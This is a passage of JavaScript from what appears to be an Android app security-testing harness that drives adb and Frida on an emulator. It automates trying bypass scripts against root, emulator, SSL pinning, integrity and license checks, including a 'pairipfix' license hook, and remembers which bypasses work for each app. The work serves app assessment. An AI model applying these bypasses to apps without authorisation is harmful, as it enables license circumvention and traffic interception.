  // Packages with no ARM native libraries (including Java-only/WebView apps)
  // cannot hit the x86_64 ARM translation linker failure. Returning before
  // device/package probes avoids force-stopping and relaunching the app
  // between every module.
  if (!Array.isArray(nativeAbis) || !nativeAbis.some((abi) => /^arm/i.test(String(abi)))) return null;
  const device = await deviceAbiState();
  if (!device.x86Guest || !device.abis.includes("arm64-v8a")) return null;
  const installedAbi = await installedPrimaryCpuAbi(packageName);
  const smokeKey = `${state.serial || ""}|${packageName}|${nativeAbis.join(",")}|${installedAbi || ""}|${device.abis.join(",")}`;
  if (!(state.arm64SmokeCache instanceof Map)) state.arm64SmokeCache = new Map();
  if (state.arm64SmokeCache.has(smokeKey)) return state.arm64SmokeCache.get(smokeKey);
  const armOnly = nativeAbis.length > 0 && nativeAbis.every((abi) => !String(abi).startsWith("x86"));
  let arm64Split = false;
  if (!armOnly && !/arm64-v8a/i.test(installedAbi)) {
    const paths = await adb(["shell", "pm", "path", packageName], { timeoutMs: 15000 }).catch(() => null);
    arm64Split = /(?:split_)?config\.arm64_v8a\.apk/i.test(String(paths?.stdout || ""));
  }
  if (!armOnly && !arm64Split && !/arm64-v8a/i.test(installedAbi)) {
    state.arm64SmokeCache.set(smokeKey, null);
    return null;
  }
  log("abi smoke probe:", `${packageName} native=${nativeAbis.join(",") || "unknown"} primaryCpuAbi=${installedAbi || "unknown"}`);
  await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
  const cleared = await adb(["shell", "logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
  // Without a clean buffer a stale crash from another app could look like this
  // launch's failure. Skip the probe rather than risk a false skip.
  if (!cleared || cleared.code !== 0) return null;
  await launchApp(packageName, "").catch(() => null);
  await sleep(15000);
  const logs = await adb(["shell", "logcat", "-d", "-t", "1200"], { timeoutMs: 30000 }).catch(() => null);
  const text = `${logs?.stdout || ""}\n${logs?.stderr || ""}`;
  const mismatch = text.match(/[^\n]*is for EM_AARCH64 \(183\) instead of EM_X86_64 \(62\)[^\n]*/i);
  if (!mismatch) {
    state.arm64SmokeCache.set(smokeKey, null);
    return null;
  }
  const crashed = /Fatal signal|SIGSEGV|SIGABRT|artQuickGenericJniTrampoline|Fatal exception/i.test(text);
  if (!crashed) {
    state.arm64SmokeCache.set(smokeKey, null);
    return null;
  }
  const library = mismatch[0].match(/([^\s!]+\.so)/)?.[1] || "an ARM64 native library";
  const result = {
    skipped: true,
    reason: `ARM64 native libraries cannot load on this x86_64 image (the bridge advertises arm64, but the linker rejects EM_AARCH64). The app crashed after launch while loading ${path.basename(library)}. Use an ARM64 device or upload a build with x86_64 libraries.`,
  };
  state.arm64SmokeCache.set(smokeKey, result);
  return result;
}

async function appProcesses(packageName) {
  // pidof only matches the exact process name. Apps with private processes
  // (for example com.example.app:client and com.example.app:engine) look
  // stopped even while they are running, so read the process table instead.
  // A busy emulator has ~25-30 KB of process rows. The default 6 KB output
  // cap truncates before the app's own PID, which makes primeApp/attach think
  // the app never started.
  const result = await adb(["shell", "ps", "-A"], { timeoutMs: 15000, maxOutput: 256 * 1024 }).catch(() => null);
  const processes = [];
  for (const line of String(result?.stdout || "").split(/\r?\n/)) {
    const parts = line.trim().split(/\s+/);
    if (parts.length < 9) continue;
    const name = parts[parts.length - 1];
    if (name === packageName || name.startsWith(`${packageName}:`)) {
      processes.push({ pid: parts[1], name });
    }
  }
  return processes;
}

async function waitForProcessGone(packageName, timeoutMs = 12000) {
  const started = Date.now();
  while (Date.now() - started < timeoutMs) {
    const processes = await appProcesses(packageName);
    if (!processes.length) return true;
    await sleep(500);
  }
  return false;
}

async function topActivityName() {
  const result = await adb(["shell", "dumpsys", "activity", "activities"], { timeoutMs: 20000, maxOutput: 300000 }).catch(() => null);
  const text = String(result?.stdout || "");
  const match = text.match(/topResumedActivity=ActivityRecord\{\S+\s+\S+\s+([^\s}]+)/)
    || text.match(/mResumedActivity:\s*ActivityRecord\{\S+\s+\S+\s+([^\s}]+)/);
  return match ? match[1] : null;
}

async function grantRuntimePermissions(packageName) {
  // Legacy apps target an SDK before runtime permissions existed. Grant what
  // they declare so the permission-review screen can be completed without
  // leaving the app without access to its data.
  const dump = await adb(["shell", "dumpsys", "package", packageName], { timeoutMs: 20000, maxOutput: 200000 }).catch(() => null);
  const text = String(dump?.stdout || "");
  const section = text.split(/requested permissions:/i)[1]?.split(/install permissions:/i)[0] || "";
  const permissions = [...new Set(section.match(/android\.permission\.[A-Z0-9_]+/g) || [])];
  for (const permission of permissions) {
    await adb(["shell", "pm", "grant", packageName, permission], { timeoutMs: 10000 }).catch(() => null);
  }
  return permissions.length;
}

async function dismissLegacyPermissionReview() {
  // Android 6+ parks apps that target an SDK below 23 on
  // ReviewPermissionsActivity. The app process does not start until the user
  // proceeds, which makes frida -f time out. Tap Continue and verify.
  for (let attempt = 0; attempt < 6; attempt += 1) {
    const top = await topActivityName();
    if (!top || !/ReviewPermissionsActivity/.test(top)) return false;
    const xml = await dumpUi();
    const nodes = uiNodes(xml || "");
    const button = nodes.find((node) => node.resourceId === "com.android.permissioncontroller:id/continue_button")
      || nodes.find((node) => /^Continue$/i.test(node.text));
    if (button) {
      log("legacy permission review", `continue button at ${button.bounds.x1},${button.bounds.y1}`);
      await tapUiNode(button).catch(() => null);
      await sleep(2000);
      if (!/ReviewPermissionsActivity/.test((await topActivityName()) || "")) return true;
      continue;
    }
    log("legacy permission review", `continue button missing; ${nodes.length} ui node(s), xml=${xml ? `${xml.length} bytes` : "unavailable"}`);
    // The list is scrollable. Move it up without starting the gesture on a
    // permission switch, then retry the dump.
    const list = nodes.find((node) => node.resourceId === "android:id/list_container")
      || nodes.find((node) => node.className === "androidx.recyclerview.widget.RecyclerView");
    const bounds = list?.bounds || { x1: 0, y1: 100, x2: 720, y2: 1160 };
    const x = Math.round((bounds.x1 + bounds.x2) / 2);
    await adb(["shell", "input", "swipe", String(x), String(bounds.y2 - 20), String(x), String(bounds.y1 + 80), "700"], { timeoutMs: 15000 }).catch(() => null);
    await sleep(600);
    // A swipe that lands on a switch can raise a confirmation dialog.
    const after = uiNodes((await dumpUi()) || "");
    const cancel = after.find((node) => node.resourceId === "android:id/button2");
    if (cancel) {
      await tapUiNode(cancel).catch(() => null);
      await sleep(600);
    }
    // Last resort: the Continue button is the bottom-right action on this
    // screen. The dump can be stale or fail while the permission controller
    // is still settling, so use the fixed action position after a retry.
    if (!xml || attempt >= 2) {
      const size = await adb(["shell", "wm", "size"], { timeoutMs: 10000 }).catch(() => null);
      const match = String(size?.stdout || "").match(/(\d+)x(\d+)/);
      if (match) {
        const width = Number(match[1]);
        const height = Number(match[2]);
        await adb(["shell", "input", "tap", String(width - 40), String(height - 40)], { timeoutMs: 15000 }).catch(() => null);
        await sleep(2000);
        if (!/ReviewPermissionsActivity/.test((await topActivityName()) || "")) return true;
      }
    }
  }
  return false;
}

async function primeApp(packageName, launcherActivity) {
  await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
  await waitForProcessGone(packageName);
  await sleep(500);
  await launchApp(packageName, launcherActivity).catch(() => null);
  const deadline = Date.now() + 20000;
  let granted = 0;
  let reviewSeen = false;
  let reviewDismissed = false;
  while (Date.now() < deadline) {
    const top = await topActivityName();
    if (top && /permissioncontroller/.test(top) && /ReviewPermissionsActivity/.test(top)) {
      if (!reviewSeen) {
        // Only grant on demand: modern apps should keep their normal runtime
        // permission prompts and should not be silently pre-granted.
        granted = await grantRuntimePermissions(packageName);
        reviewSeen = true;
      }
      if (await dismissLegacyPermissionReview()) reviewDismissed = true;
      await sleep(3000);
      continue;
    }
    const processes = await appProcesses(packageName);
    if (processes.length && top && top.startsWith(packageName)) {
      return { ok: true, granted, reviewSeen, reviewDismissed, top, processes };
    }
    await sleep(700);
  }
  const processes = await appProcesses(packageName);
  return { ok: processes.length > 0, granted, reviewSeen, reviewDismissed, top: await topActivityName(), processes };
}

function normalizeObservation(value) {
  if (!value || typeof value !== "object") return value;
  let item = value;
  // Interleaved/duplicated Frida output can nest the real payload under
  // `type`. Unwrap it so observations always carry a string type.
  if (item.type && typeof item.type === "object" && typeof item.type.type === "string") {
    item = { ...item, ...item.type, type: item.type.type };
  }
  if (item.type !== undefined && typeof item.type !== "string") {
    item = { ...item, type: "observation" };
  }
  return item;
}

function parseFridaLine(line) {
  const messageMatch = line.match(/message:\s*(\{.*\})\s*(?:data:|$)/);
  if (messageMatch) {
    const text = messageMatch[1]
      .replace(/([{,]\s*)'([^']+)'(\s*:)/g, '$1"$2"$3')
      .replace(/:\s*'([^']*)'/g, ': "$1"')
      .replace(/\bNone\b/g, "null")
      .replace(/\bTrue\b/g, "true")
      .replace(/\bFalse\b/g, "false");
    try { return JSON.parse(text); } catch { /* fall through */ }
  }
  const start = line.indexOf("{");
  if (start >= 0) {
    try { return JSON.parse(line.slice(start)); } catch { /* ignore */ }
  }
  return null;
}

const FRIDA_ATTACH_FAILURE_PATTERN = /Failed to spawn|Failed to attach|unable to access process with pid|unable to connect|connection is closed|spawn already in progress|Failed to load script|Waiting for USB device to appear|no devices\/emulators found|device '[^']*' not found|device offline|no such process|no process found/i;

function fridaAttachFailed(result) {
  if (!result) return true;
  const output = `${result.stdout || ""}\n${result.stderr || ""}`;
  return result.code !== 0 || FRIDA_ATTACH_FAILURE_PATTERN.test(output);
}

async function runFridaAttached(packageName, launcherActivity, scriptPaths, seconds, { attempts = 2 } = {}) {
  // frida -f waits for the app to launch. Legacy packages can sit on
  // ReviewPermissionsActivity forever, so launch the app ourselves, dismiss
  // the review, and attach to the already-running process instead.
  let last = null;
  for (let attempt = 0; attempt < attempts; attempt += 1) {
    const prime = await primeApp(packageName, launcherActivity);
    if (!prime.processes.length) {
      last = {
        argv: ["frida", "-U", "-p", ""],
        result: { code: -1, signal: null, stdout: "", stderr: "App process did not start for Frida attach.", timedOut: false, duration_ms: 0 },
        processName: packageName,
        prime,
      };
      continue;
    }
    const target = prime.processes.find((item) => item.name === packageName)
      || prime.processes.find((item) => /:client$/.test(item.name))
      || prime.processes[0];
    const argv = ["frida", "-U", "-p", String(target.pid)];
    for (const scriptPath of scriptPaths) argv.push("-l", scriptPath);
    argv.push("-q", "-t", String(seconds));
    const fridaPromise = run(argv, { timeoutMs: (seconds + 8) * 1000, maxOutput: 50000 });
    await sleep(1200);
    const interaction = interact(packageName, { events: 150, timeoutMs: Math.max(30000, (seconds + 6) * 1000) });
    const result = await fridaPromise;
    try { interaction.child.kill("SIGKILL"); } catch { /* ignore */ }
    await interaction.promise.catch(() => null);
    last = { argv, result, processName: target.name, prime };
    if (!fridaAttachFailed(result)) return last;
    const output = `${result.stdout || ""}\n${result.stderr || ""}`;
    log(
      "frida attach failed",
      packageName,
      "pid",
      target.pid,
      /unable to access process|no such process|no process found/i.test(output) ? "process was stale or inaccessible" : "instrumentation error",
    );
    if (attempt + 1 < attempts) {
      await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
      await waitForProcessGone(packageName, 5000).catch(() => null);
      await sleep(700);
    }
  }
  return last;
}

function crashTextShowsArm64Translation(text) {
  return /Guest architecture: 'arm64'/i.test(text)
    && /(EM_AARCH64 \(183\) instead of EM_X86_64 \(62\)|artQuickGenericJniTrampoline)/i.test(text);
}

async function readCrashBuffer() {
  const result = await adb(["logcat", "-b", "crash", "-d"], { timeoutMs: 20000 }).catch(() => null);
  return `${result?.stdout || ""}\n${result?.stderr || ""}`;
}

async function readRecentLogcat(packageName) {
  const pid = await currentPackagePid(packageName);
  if (!pid) return "";
  const pidArg = pid.split(/\s+/)[0];
  const result = await adb(["logcat", "-d", "-t", "300", "--pid", pidArg], { timeoutMs: 20000 }).catch(() => null);
  return `${result?.stdout || ""}${result?.stderr || ""}`;
}

async function readRecentLogcatAll() {
  const result = await adb(["logcat", "-d", "-t", "300"], { timeoutMs: 20000 }).catch(() => null);
  return `${result?.stdout || ""}${result?.stderr || ""}`;
}

function missingHookScripts(text) {
  const add = [];
  if (/LicenseClient|LicenseCheckException|Local install check|license check failed/i.test(text)) add.push("pairipfix.js");
  if (/SSLHandshakeException|CertPathValidator|Trust anchor|CertificatePinner|TrustManager|pinning/i.test(text)) add.push("ssl-unpinning.js", "native-ssl-unpinning.js");
  if (/root(?:ed)? device detected|su binary|supersu|magisk|emulator detected|running on (?:an )?emulator|debugger detected|tamper detected|integrity check failed|root detection/i.test(text)) add.push("bypass.js");
  return add;
}

const HOOK_MEMORY_FILE = String(process.env.ANDROID_HOOK_MEMORY_FILE || "/data/android-hook-memory.json");
const REUSABLE_HOOKS = new Set(["bypass.js", "pairipfix.js", "ssl-unpinning.js", "native-ssl-unpinning.js"]);

function readHookMemory() {
  try {
    const raw = JSON.parse(fs.readFileSync(HOOK_MEMORY_FILE, "utf8"));
    return raw && typeof raw === "object" ? raw : {};
  } catch {
    return {};
  }
}

function writeHookMemory(memory) {
  try {
    fs.mkdirSync(path.dirname(HOOK_MEMORY_FILE), { recursive: true });
    fs.writeFileSync(HOOK_MEMORY_FILE, `${JSON.stringify(memory, null, 2)}\n`, "utf8");
  } catch (error) {
    log("hook memory write failed", error?.message || error);
  }
}

const hookMemory = readHookMemory();

function knownHooks(packageName) {
  const list = hookMemory[packageName]?.scripts;
  return Array.isArray(list) ? list.filter((script) => REUSABLE_HOOKS.has(script)) : [];
}

function rememberHook(packageName, script, source = "module") {
  if (!REUSABLE_HOOKS.has(script) || !packageName) return false;
  const entry = hookMemory[packageName] && typeof hookMemory[packageName] === "object"
    ? hookMemory[packageName]
    : { scripts: [] };
  const scripts = Array.isArray(entry.scripts) ? entry.scripts : [];
  if (scripts.includes(script)) return false;
  scripts.push(script);
  hookMemory[packageName] = { ...entry, scripts, updated_at: new Date().toISOString(), source };
  writeHookMemory(hookMemory);
  log("hook memory: remembered", script, "for", packageName);
  return true;
}

function forgetHook(packageName, script) {
  const entry = hookMemory[packageName];
  if (!entry || !Array.isArray(entry.scripts)) return;
  const next = entry.scripts.filter((item) => item !== script);
  if (next.length === entry.scripts.length) return;
  if (next.length) hookMemory[packageName] = { ...entry, scripts: next, updated_at: new Date().toISOString() };
  else delete hookMemory[packageName];
  writeHookMemory(hookMemory);
  log("hook memory: forgot", script, "for", packageName);
}

function runInventoryModule(module) {
  if (module?.id === "component_matrix") {
    return {
      id: "component_matrix",
      label: module.label || "Component permission matrix",
      kind: "inventory",
      status: "completed",
      reason: module.reason || "Component permission matrix collected.",
      observations: Array.isArray(module.observations) ? module.observations : [],
      commands: [],
    };
  }
  const inventory = module?.inventory || {};
  const observations = [];
  if (inventory.package_name || inventory.version_name) {
    observations.push({
      type: "supply_chain.package",
      package: inventory.package_name || null,
      version_name: inventory.version_name || null,
      version_code: inventory.version_code || null,
      min_sdk: inventory.min_sdk ?? null,
      target_sdk: inventory.target_sdk ?? null,
    });
  }
  for (const tracker of Array.isArray(inventory.trackers) ? inventory.trackers : []) {
    observations.push({ type: "supply_chain.tracker", vendor: String(tracker) });
  }
  for (const framework of Array.isArray(inventory.frameworks) ? inventory.frameworks : []) {
    if (!framework?.id) continue;
    observations.push({
      type: "supply_chain.framework",
      id: framework.id,
      label: framework.label || framework.id,
      category: framework.category || null,
      confidence: framework.confidence || null,
    });
  }
  const abis = Array.isArray(inventory.native_abis) ? inventory.native_abis : [];
  if (abis.length) observations.push({ type: "supply_chain.native_abi", abis });
  const schemes = Array.isArray(inventory.signing?.schemes) ? inventory.signing.schemes : [];
  if (schemes.length || inventory.signing?.subject || inventory.signing?.debug_certificate) {
    observations.push({
      type: "supply_chain.signing",
      schemes,
      debug_certificate: Boolean(inventory.signing?.debug_certificate),
      subject: inventory.signing?.subject || null,
      issuer: inventory.signing?.issuer || null,
      sha256: inventory.signing?.sha256 || null,
    });
  }
  const trackers = observations.filter((item) => item.type === "supply_chain.tracker").length;
  const frameworks = observations.filter((item) => item.type === "supply_chain.framework").length;
  const appLabel = inventory.package_name
    ? `${inventory.package_name}${inventory.version_name ? ` ${inventory.version_name}` : ""}${inventory.version_code ? ` (${inventory.version_code})` : ""}`
    : null;
  const parts = [
    appLabel,
    inventory.min_sdk != null || inventory.target_sdk != null
      ? `SDK ${inventory.min_sdk ?? "?"}-${inventory.target_sdk ?? "?"}`
      : null,
    trackers ? `${trackers} third-party SDK/tracker signal${trackers === 1 ? "" : "s"}` : null,
    frameworks ? `${frameworks} framework signal${frameworks === 1 ? "" : "s"}` : null,
    abis.length ? `ABIs ${abis.join(", ")}` : null,
    schemes.length ? `signing ${schemes.join(", ")}` : null,
  ].filter(Boolean);
  return {
    id: module.id,
    label: module.label || "Third-party SDK and supply chain",
    kind: "inventory",
    safety: module.safety || "read_only",
    status: observations.length ? "completed" : "not_reproduced",
    reason: observations.length
      ? `Supply-chain inventory: ${parts.join("; ")}. This is an inventory, not a vulnerability finding.`
      : "The package did not expose a third-party SDK, framework, native ABI, or signing signal to inventory.",
    observations,
    commands: [],
  };
}

async function runControlMatrixModule(module, packageName, moduleLauncher) {
  const started = Date.now();
  const observations = [];
  const commands = [];
  let fridaReady = false;
  try { fridaReady = await ensureFrida(); } catch { fridaReady = false; }

  const probe = async (label, scripts) => {
    const probeStarted = Date.now();
    await adb(["logcat", "-b", "crash", "-c"], { timeoutMs: 15000 }).catch(() => null);
    await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
    await waitForProcessGone(packageName).catch(() => null);
    await sleep(900);
    let argv = [];
    let output = "";
    let exitCode = null;
    if (scripts.length && fridaReady) {
      argv = ["frida", "-U", "-f", packageName];
      for (const script of scripts) argv.push("-l", path.join(FRIDA_DIR, script));
      argv.push("-q", "-t", "12");
      const fridaPromise = run(argv, { timeoutMs: 24000, maxOutput: 30000 });
      await sleep(3000);
      const interaction = interact(packageName, { events: 60, timeoutMs: 10000 });
      const result = await fridaPromise.catch((error) => ({ code: -1, stdout: "", stderr: String(error?.message || error) }));
      try { interaction.child.kill("SIGKILL"); } catch { /* ignore */ }
      await interaction.promise.catch(() => null);
      output = `${result.stdout || ""}\n${result.stderr || ""}`;
      exitCode = result.code;
    } else {
      argv = ["adb", "shell", "monkey", "-p", packageName, "1"];
      await launchApp(packageName, moduleLauncher).catch(() => null);
      const interaction = interact(packageName, { events: 60, timeoutMs: 10000 });
      await interaction.promise.catch(() => null);
    }
    await sleep(1200);
    const pid = await currentPackagePid(packageName).catch(() => "");
    const activity = await adb(["shell", "dumpsys", "activity", "activities"], { timeoutMs: 15000 }).catch(() => null);
    const activityText = String(activity?.stdout || "");
    const resumedLine = activityText.split(/\r?\n/).find((line) => /mResumedActivity|topResumedActivity/.test(line)) || "";
    const logcat = await readRecentLogcat(packageName).catch(() => "");
    const crash = await readCrashBuffer().catch(() => "");
    const text = `${output}\n${logcat}\n${crash}\n${resumedLine}`;
    const gatePattern = /root(?:ed)? device detected|device is rooted|emulator detected|running on (?:an )?emulator|not licensed|license check failed|tamper detected|integrity check failed|SSLHandshakeException|CertPathValidatorException|Trust anchor .* not found|security exception/i;
    const hardGate = gatePattern.test(text);
    const signals = [...new Set((text.match(/root(?:ed)? device|emulator|frida|debugger|tamper|integrity|license|SSLHandshake|CertPath|Trust anchor|pinning|certificate/gi) || [])
      .map((item) => item.toLowerCase()))];
    const functional = Boolean(pid) && !hardGate;
    const resumed = Boolean(resumedLine && resumedLine.includes(packageName));
    observations.push({
      type: "control.run",
      set: label,
      scripts,
      functional,
      pid: Boolean(pid),
      resumed,
      gate: hardGate,
      signals,
    });
    commands.push({
      id: `control_matrix:${label}`,
      label: `Control matrix: ${label}`,
      argv,
      exit_code: exitCode,
      stdout: `${output}\n${resumedLine}${signals.length ? `\nsignals: ${signals.join(", ")}` : ""}`.slice(0, 3000),
      stderr: "",
      duration_ms: Date.now() - probeStarted,
      status: functional ? "confirmed" : "not_reproduced",
    });
    return { label, scripts, functional, pid: Boolean(pid), resumed, hardGate, signals };
  };

  const baseline = await probe("baseline", []);
  const candidates = [
    ["bypass", ["bypass.js"]],
    ["pinning", ["ssl-unpinning.js", "native-ssl-unpinning.js"]],
    ["bypass+pinning", ["bypass.js", "ssl-unpinning.js", "native-ssl-unpinning.js"]],
  ];
  if (fs.existsSync(path.join(FRIDA_DIR, "pairipfix.js"))) {
    candidates.push(["pairip", ["pairipfix.js"]]);
    candidates.push(["bypass+pairip", ["bypass.js", "pairipfix.js"]]);
    candidates.push(["bypass+pinning+pairip", ["bypass.js", "ssl-unpinning.js", "native-ssl-unpinning.js", "pairipfix.js"]]);
  }
  const runs = [];
  if (fridaReady) {
    for (const [label, scripts] of candidates) {
      if (!scripts.every((script) => fs.existsSync(path.join(FRIDA_DIR, script)))) continue;
      runs.push(await probe(label, scripts));
    }
  }
  const functionalRun = runs.find((run) => run.functional);
  const baselineFunctional = baseline.functional;
  // Only call this a control bypass when the baseline actually showed a
  // control gate. A crash or an unrelated launch failure is not a bypass.
  const required = !baselineFunctional && baseline.hardGate && Boolean(functionalRun);
  const minimalSet = required ? functionalRun.label : null;
  const notRequired = runs.filter((run) => !run.functional).map((run) => run.label);
  const status = baselineFunctional ? "not_reproduced" : (required ? "confirmed" : "inconclusive");
  const reason = baselineFunctional
    ? "The app launched and remained functional without any bypass scripts; no bypass was required for the observed flow."
    : required
      ? `The baseline run was blocked by a control gate; ${minimalSet} made the app functional.`
      : (!baseline.hardGate
        ? "The baseline run did not reach a functional state, but no root, emulator, pinning, integrity, or license gate was observed; the matrix is inconclusive."
        : (fridaReady
          ? "The baseline run was blocked, but none of the tested bypass sets made the app functional."
          : "The baseline run was blocked; Frida is unavailable, so bypass sets could not be tested."));
  observations.push({
    type: "control.baseline",
    functional: baselineFunctional,
    pid: baseline.pid,
    resumed: baseline.resumed,
    gate: baseline.hardGate,
    signals: baseline.signals,
  });
  observations.push({
    type: "control.result",
    baseline_functional: baselineFunctional,
    required,
    minimal_set: minimalSet,
    not_required: notRequired,
    tested: runs.map((run) => run.label),
    baseline_signals: baseline.signals,
    frida_ready: fridaReady,
  });
  return {
    id: module.id,
    label: module.label,
    kind: "matrix",
    safety: module.safety,
    status,
    reason,
    observations,
    commands,
    duration_ms: Date.now() - started,
  };
}

async function runFridaModule(module, packageName, moduleLauncher) {
  const deviceState = await adb(["get-state"], { timeoutMs: 8000 }).catch(() => null);
  if (!deviceState || deviceState.code !== 0 || !/^device\s*$/m.test(String(deviceState.stdout || ""))) {
    return {
      id: module.id,
      label: module.label,
      kind: "frida",
      status: "inconclusive",
      reason: "The emulator went offline before this module started, so it was not exercised. This is an environment result, not a security finding.",
      observations: [],
    };
  }
  const installedPath = await installedPackagePath(packageName);
  if (!installedPath) {
    return {
      id: module.id,
      label: module.label,
      kind: "frida",
      status: "inconclusive",
      reason: "The app is not installed on the device after an emulator reset, so the hooked APIs were not exercised. This is an environment result, not a security finding.",
      observations: [],
    };
  }
  const ready = await ensureFrida();
  if (!ready) {
    return {
      id: module.id,
      label: module.label,
      kind: "frida",
      status: "inconclusive",
      reason: state.fridaReason || "Frida server could not start on this device, so the runtime hooks were not exercised.",
      observations: [],
    };
  }
  if (state.arm64TranslationBroken) {
    const patched = await installedExtractNativeLibs(packageName).catch(() => null);
    if (patched === true) state.arm64TranslationBroken = null;
  }
  if (state.arm64TranslationBroken) {
    return {
      id: module.id,
      label: module.label,
      kind: "frida",
      status: "skipped",
      reason: state.arm64TranslationBroken,
      observations: [],
    };
  }
  if (!(state.fridaStartupScripts instanceof Set)) state.fridaStartupScripts = new Set();
  const rememberedHooks = knownHooks(packageName);
  for (const script of rememberedHooks) state.fridaStartupScripts.add(script);
  const memoryScripts = [...rememberedHooks];
  if (memoryScripts.length && !state.hookMemoryLogged) {
    state.hookMemoryLogged = true;
    log("hook memory: reusing", memoryScripts.join(","), "for", packageName);
  }
  const requestedScripts = Array.isArray(module.scripts) && module.scripts.length
    ? module.scripts
    : [module.script || `${module.id}.js`];
  const scriptPaths = [];
  const generatedScripts = [];
  for (const script of requestedScripts) {
    const scriptSource = path.join(FRIDA_DIR, script);
    if (!fs.existsSync(scriptSource)) {
      return { id: module.id, label: module.label, kind: "frida", status: "skipped", reason: `Frida script ${script} is not available.`, observations: [] };
    }
    let source = null;
    try { source = fs.readFileSync(scriptSource, "utf8"); } catch { source = null; }
    let generated = false;
    if (source && (module.synthetic_imei || module.mode === "synthetic")) {
      source = source.replace("__HELIOSCAN_SYNTHETIC_IMEI__", String(module.synthetic_imei || "356938035643809"));
      generated = true;
    }
    if (source && module.id === "play_requirements") {
      source = source.replace("__HELIOSCAN_PLAY_CERT_B64__", String(state.playCertB64 || ""));
      generated = true;
    }
    if (generated && source != null) {
      const generatedScript = path.join(os.tmpdir(), `frida-${module.id}-${crypto.randomBytes(4).toString("hex")}.js`);
      fs.writeFileSync(generatedScript, source, "utf8");
      generatedScripts.push(generatedScript);
      scriptPaths.push(generatedScript);
    } else {
      scriptPaths.push(scriptSource);
    }
  }
  const startupScripts = state.fridaStartupScripts instanceof Set
    ? [...state.fridaStartupScripts]
    : (state.pairipDetected ? ["pairipfix.js"] : []);
  const startupFiles = startupScripts
    .map((name) => path.isAbsolute(String(name)) ? String(name) : path.join(FRIDA_DIR, name))
    .filter((file) => fs.existsSync(file) && !scriptPaths.some((item) => path.basename(item) === path.basename(file)));
  if (startupFiles.length) scriptPaths.unshift(...startupFiles);
  const loadFailurePattern = /Failed to load script|connection is closed|unable to connect|Failed to spawn|spawn already in progress|frida:.*(?:error|failed)|Waiting for USB device to appear|no devices\/emulators found|device '[^']*' not found|device offline/i;
  // The bypass module is the process the later Frida modules attach to. It
  // must keep the app alive; monkey can press Back/Home and kill the process,
  // which defeats sticky sessions.
  const preserveProcess = module.id === "bypass";
  const execute = async (seconds) => {
    await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
    await adb(["logcat", "-b", "crash", "-c"], { timeoutMs: 15000 }).catch(() => null);
    await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => {});
    await waitForProcessGone(packageName);
    await sleep(1200);
    const argv = ["frida", "-U", "-f", packageName];
    for (const scriptPath of scriptPaths) argv.push("-l", scriptPath);
    argv.push("-q", "-t", String(seconds));
    // Show the long-running Frida command while it is in flight; otherwise the
    // module UI only says "waiting for the first command".
    recordSuiteProgress({
      id: `${module.id}:frida`,
      label: `${module.label || "Frida"} — spawn ${packageName}`,
      argv,
      phase: "frida",
      probe_id: `${module.id}:frida`,
      exit_code: null,
      stdout: "",
      stderr: "",
      timed_out: false,
      duration_ms: 0,
    });
    const fridaPromise = run(argv, { timeoutMs: (seconds + 8) * 1000, maxOutput: 50000 });
    // Let Frida finish spawning before the monkey launches the app. Starting
    // both at once causes "spawn already in progress" on some devices.
    await sleep(3000);
    // Authenticated runs spawn the default entry point, then navigate to the
    // activity that existed after sign-in. The process and Frida session stay
    // alive, but the app exercises its authenticated UI and API surface.
    if (module.launcher_activity) {
      await launchApp(packageName, module.launcher_activity).catch(() => null);
      await sleep(1500);
    } else if (moduleLauncher) {
      // Frida 17 can let the spawn's first activity pass before the agent's
      // Java hooks are active. Reopen the launcher once hooks are installed so
      // onCreate/onResume work (storage, crypto, clipboard, telephony) is
      // actually observed instead of reported as not exercised.
      await launchApp(packageName, moduleLauncher).catch(() => null);
      await sleep(1500);
    }
    // Some modules need a specific entry point (for example the WebView bridge
    // deep link) before the generic monkey interaction starts. Run those
    // commands while the Frida session is already attached.
    for (const pre of module.pre_commands || []) {
      const argv = Array.isArray(pre?.argv)
        ? pre.argv
        : ["shell", ...String(pre?.command || pre || "").trim().split(/\s+/)];
      if (argv.length) await adb(argv, { timeoutMs: 30000 }).catch(() => null);
    }
    if (module.pre_commands?.length) await sleep(1500);
    const interaction = preserveProcess ? null : interact(packageName, { events: 150, timeoutMs: Math.max(30000, (seconds + 6) * 1000) });
    const result = await fridaPromise;
    if (interaction) {
      try { interaction.child.kill("SIGKILL"); } catch { /* ignore */ }
      await interaction.promise.catch(() => null);
    }
    return { argv, result };
  };
  // Sticky sessions: once the app has been spawned with the startup hooks and
  // is running, later modules attach to the same process instead of killing it
  // and re-running the whole launch/license sequence. Restart only when the app
  // is gone or the attach fails.
  const executeAttached = async (seconds, attachPid = livePid) => {
    await adb(["logcat", "-b", "crash", "-c"], { timeoutMs: 15000 }).catch(() => null);
    // Attach by PID: frida -n name lookup is unreliable on Android images and
    // can fail immediately even while the instrumented process is healthy.
    const argv = ["frida", "-U", "-p", String(attachPid)];
    for (const scriptPath of scriptPaths) argv.push("-l", scriptPath);
    argv.push("-q", "-t", String(seconds));
    const fridaPromise = run(argv, { timeoutMs: (seconds + 8) * 1000, maxOutput: 50000 });
    await sleep(1800);
    if (module.launcher_activity) {
      await launchApp(packageName, module.launcher_activity).catch(() => null);
      await sleep(1500);
    } else if (moduleLauncher) {
      await launchApp(packageName, moduleLauncher).catch(() => null);
      await sleep(1500);
    }
    for (const pre of module.pre_commands || []) {
      const preArgv = Array.isArray(pre?.argv)
        ? pre.argv
        : ["shell", ...String(pre?.command || pre || "").trim().split(/\s+/)];
      if (preArgv.length) await adb(preArgv, { timeoutMs: 30000 }).catch(() => null);
    }
    if (module.pre_commands?.length) await sleep(1500);
    const interaction = preserveProcess ? null : interact(packageName, { events: 150, timeoutMs: Math.max(30000, (seconds + 6) * 1000) });
    const result = await fridaPromise;
    if (interaction) {
      try { interaction.child.kill("SIGKILL"); } catch { /* ignore */ }
      await interaction.promise.catch(() => null);
    }
    return { argv, result };
  };
  const spawnFailurePattern = /Failed to spawn|unexpectedly timed out while waiting for app to launch|spawn already in progress/i;
  // On an x86_64 emulator with ARM native-bridge support, a normal launch can
  // run an arm64-only app through libndk_translation, but Frida's spawn path
  // can start the process as x86_64. The app then cannot load its arm64-only
